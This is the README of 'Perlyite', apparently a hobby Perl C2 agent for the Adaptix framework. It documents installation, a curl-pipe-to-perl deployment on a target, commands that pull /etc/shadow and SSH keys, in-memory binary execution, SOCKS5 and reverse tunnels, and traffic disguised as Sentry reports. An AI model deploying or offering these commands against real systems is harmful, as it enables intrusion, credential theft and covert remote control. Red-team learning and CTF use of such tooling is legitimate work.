# Perlyite Agent

A lightweight, feature-rich Perl-based C2 agent for the Adaptix Framework with SOCKS5 proxy support and background job management.

## Table of Contents

- [Overview](#overview)
- [Features](#features)
- [Architecture](#architecture)
- [Installation](#installation)
- [Configuration](#configuration)
- [Command Reference](#command-reference)
- [Tunneling & Proxying](#tunneling--proxying)
- [Development](#development)
- [Project Structure](#project-structure)

---

## Overview

Perlyite is a command-and-control agent written in pure Perl, designed to work seamlessly with the Adaptix C2 framework. It provides comprehensive system control, file operations, process management, and networking features including TCP tunneling, reverse port forwarding, and SOCKS5 proxy capabilities. The listener is taken from [PaperShell](https://github.com/ArturLukianov/PaperShell). 

I created this agent as a learning project to try and discover how agents actually interact with Adaptix, and also to use for various CTF activities. While I achieved my goal of creating the agent, I'm not very satisfied with the end results. There's a lot of room for improvement here, however that's true of everything. This was the first time I've programmed in perl since leaving University, I wasn't good at it then and now I'm still quite bad. Due to that the code quality is fairly low, I didn't remember dispatch tables were a thing until I started creating the readme. I went back and added them, but like... Also, I had an AI go through the code and add comments, though it seemed to focus on the socks/portfwd sections.

I suppose this is the final version for this agent, I would like to rework it however feel that doing so would be too much of an undertaking at the moment. Instead, this project will serve as my inspiration for starting from a fresh template instead of borrowing bits from others. I'd like to document that process, so hopefully this posting will be accompanied by a blog post.

Ah, almost forgot. Perlyite is named after the language it's coded in, Perl, and [Peryite](https://en.uesp.net/wiki/Lore:Peryite), the daedric prince of Pestilence. I would pronounce it "Pearly-Ite", but without a hesitation.

**Based on**: [PaperShell](https://github.com/ArturLukianov/PaperShell)

[https://teletype.in/@magnummalum/adaptixc2-create-agent](https://teletype.in/@magnummalum/adaptixc2-create-agent)

---

## Features

### Core Capabilities

- **File System Operations**
  - Directory navigation (cd, pwd, ls)
  - File reading and writing (cat, upload, download)
  - File deletion (rm)

- **Process Management**
  - Execute commands with arguments (run)
  - Background job execution with streaming output
  - Process listing and killing (ps, kill)
  - Job management (jobs, jobout, jobkill)

- **Binary Execution**
  - Memory-only binary execution (runfd) using Linux memfd_create
  - Full stdin/stdout/stderr capture

- **Networking**
  - TCP tunneling (local and reverse port forwarding)
  - SOCKS5 proxy server with optional authentication

---

## Architecture

### Component Overview

```
Perlyite/
├── perlyite_agent/          # Agent component
│   ├── pl_agent.go          # Go bridge for Adaptix integration
│   ├── pl_main.go           # Agent lifecycle management
│   └── src_perlyite/
│       └── perlyite.pl      # Core Perl agent implementation
└── perlyite_listener_http/  # HTTP listener component
    ├── pl_http.go           # HTTP protocol handler
    ├── pl_listener.go       # Listener implementation
    └── pl_main.go           # Listener lifecycle management
```

### Protocol Details

- **Transport**: HTTP POST requests disguised as Sentry error reporting
- **Encoding**: JSON payloads with hex-encoded binary data
- **Task Format**: Base64-encoded JSON commands
- **Response Format**: JSON arrays with command results

---

## Installation

### Prerequisites

- **Adaptix C2 Framework** installed and configured
- **Go 1.18+** for building extenders
- **Perl 5.10+** with core modules

### Build & Install

1. **Build the HTTP Listener**:
   ```bash
   cd perlyite_listener_http
   make
   ```
   Copy `dist/` contents to `AdaptixC2/dist/extenders/perlyite_listener_http/`

2. **Build the Agent**:
   ```bash
   cd perlyite_agent
   make
   ```
   Copy `dist/` contents to `AdaptixC2/dist/extenders/perlyite_agent/`

3. **Register Extenders**:
   Edit `AdaptixC2/profile.json` and add:
   ```json
   "extenders": [
       "extenders/perlyite_listener_http/config.json",
       "extenders/perlyite_agent/config.json"
   ]
   ```

4. **Restart Adaptix C2**:
   The agent should be loaded automatically.

---

## Configuration

### Listener Configuration

Create a new HTTP listener in Adaptix with:
- **Bind Address**: Interface to listen on (0.0.0.0 for all)
- **Port**: TCP port for C2 communication (default: 8080)
- **Callback Address**: External IP:Port for agent connections

### Agent Generation

1. In Adaptix create a Perlyite listener
2. Right click the listener -> Generate Agent
3. Save the agent somewhere
4. Deploy `perlyite.pl` to target system, this can be done with by hosting the file on a web server, curl, and pipe:
```sh
curl http://192.168.50.50/perlyite.pl | perl
```

---

## Command Reference

### File Operations

#### `cat <path>`
Read and display file contents.
```bash
cat /etc/passwd
cat /var/log/syslog
```

#### `ls [path]`
List directory contents with detailed metadata.
```bash
ls                  # List current directory
ls /etc            # List specific directory
ls /var/log/      # List with trailing slash
```

Output includes: permissions, links, owner, group, size, modification time, filename

#### `cd <path>`
Change current working directory.
```bash
cd /tmp
cd ../
cd /var/www/html
```

#### `pwd`
Print current working directory.
```bash
pwd
```

#### `download <remote_path>`
Download file from target to C2 server.
```bash
download /etc/shadow
download /home/user/.ssh/id_rsa
```

#### `upload <local_file> <remote_path>`
Upload file from C2 server to target.
```bash
upload payload.sh /tmp/update.sh
upload exploit.elf /tmp/.hidden
```

#### `rm <path>`
Remove file or directory.
```bash
rm /tmp/test.log
rm /var/tmp/payload
```

### Process Management

#### `run <command> [args]`
Execute command and capture output.
```bash
run whoami
run ps aux
run netstat -tulpn
run uname -a
```

Background execution for long-running commands:
- Automatically spawned as background job
- Output streamed to temporary files
- Use `jobs`, `jobout`, `jobkill` to manage

#### `runfd <binary_file> [args]`
Execute binary from memory without writing to disk.
```bash
runfd /tools/nmap -sV -p 80,443 target.com
runfd /tools/pspy64
```

#### `ps`
List running processes.
```bash
ps
```
Output: PID, USER, COMMAND

#### `kill <pid>`
Terminate process by PID.
```bash
kill 1234
```

### Job Management

Long-running commands automatically spawn background jobs.

#### `jobs`
List all active background jobs.
```bash
jobs
```
Output: JOB_ID, TASK_ID, STATUS, RUNTIME, COMMAND

#### `jobout <job_id>`
Retrieve current output from running job.
```bash
jobout 1
```

Supports streaming output - can be called multiple times to monitor progress.

#### `jobkill <job_id>`
Terminate job and retrieve final output.
```bash
jobkill 1
```

### System Information

#### `id`
Display current user and group information.
```bash
id
```
Output: uid, gid, groups with names


### Agent Control

#### `sleep <time> [jitter]`
Modify callback interval.
```bash
sleep 60              # 60 seconds
sleep 5m              # 5 minutes
sleep 1h30m           # 1 hour 30 minutes
sleep 30 10           # 30s with 10% jitter
```

Jitter adds random delay (0-10% of sleep time).

#### `terminate`
Gracefully terminate agent.
```bash
terminate
```
- Cleans up temporary files
- Terminates all background jobs
- Closes all tunnels

---

## Tunneling & Proxying

### SOCKS5 Proxy

Start a SOCKS5 proxy server on the target system.

#### Start SOCKS5 Server (No Auth)
```bash
socks start 1080
socks start 1080 -h 0.0.0.0
```

#### Start SOCKS5 Server (With Auth)
```bash
socks start 1080 admin secret -auth 
```

#### Stop SOCKS5 Server
```bash
socks stop 1080
```

### Local Port Forwarding

Forward connections from teamserver to target network.

#### Start Local Port Forward
```bash
lportfwd start 8080 192.168.1.100 80 -lhost 0.0.0.0
```

#### Stop Local Port Forward
```bash
lportfwd stop 8080
```

### Reverse Port Forwarding

Forward connections from target network to teamserver.

#### Start Reverse Port Forward
```bash
rportfwd start 3389 teamserver.com 13389
```

#### Stop Reverse Port Forward
```bash
rportfwd stop 3389
```

---

## Development

### Extending Functionality

To add a new command:

1. **Add command handler** in `perlyite.pl`:
   ```perl
   sub cmd_mycommand {
       my ($data, $task_id) = @_;
       # Implementation
       return create_response("mycommand", $task_id, output => $result);
   }
   ```

2. **Register in dispatch table**:
   ```perl
   my %command_handlers = (
       # ...
       mycommand => \&cmd_mycommand,
   );
   ```

3. **Add Go bridge** in `pl_agent.go`:
   ```go
   case "mycommand":
       // Parse arguments
       commandData["param"] = args["param"]
   ```

4. **Add command definition** in `ax_config.axs`:
   ```javascript
   let cmd_my = ax.create_command("mycommand", "Description", "mycommand arg", "Task: mycommand");
   cmd_my.addArgString("param", true);
   ```

### Testing

```bash
# Syntax check
perl -c perlyite.pl

# Dry run with custom callback
CALLBACK_HOST=127.0.0.1 CALLBACK_PORT=8080 perl perlyite.pl

# Build agent module
cd perlyite_agent
make clean && make
```

---

## Project Structure

```
Perlyite/
├── README.md                          # This file
├── LICENSE                            # Project license
│
├── perlyite_agent/                    # Agent component
│   ├── ax_config.axs                  # Adaptix command definitions
│   ├── config.json                    # Agent module configuration
│   ├── go.mod                         # Go module definition
│   ├── Makefile                       # Build automation
│   ├── pl_agent.go                    # Agent task handler
│   ├── pl_main.go                     # Agent entry point
│   └── src_perlyite/
│       └── perlyite.pl                # Core Perl agent 
│
└── perlyite_listener_http/            # HTTP listener component
    ├── ax_config.axs                  # Listener UI configuration
    ├── config.json                    # Listener module configuration
    ├── go.mod                         # Go module definition
    ├── Makefile                       # Build automation
    ├── pl_http.go                     # HTTP protocol handler
    ├── pl_listener.go                 # Listener implementation
    └── pl_main.go                     # Listener entry point
```

### Cleanup

When the agent's process dies so do all tunnels, jobs, etc, but it's best practice to do the following before terminating operations:
```bash
# Stop all tunnels
socks stop 1080
lportfwd stop 8080
rportfwd stop 3389

# Kill background jobs
jobs
jobkill <id>

# Terminate agent
terminate
```

Manual cleanup on target system:
```bash
# Remove temporary files
rm -f /tmp/perlyite_*

# Kill agent process
pkill -f perlyite.pl
```
---

## Credits

- **Original Project**: [PaperShell](https://github.com/ArturLukianov/PaperShell)
- **Framework**: [Adaptix C2](https://github.com/Adaptix-Framework)

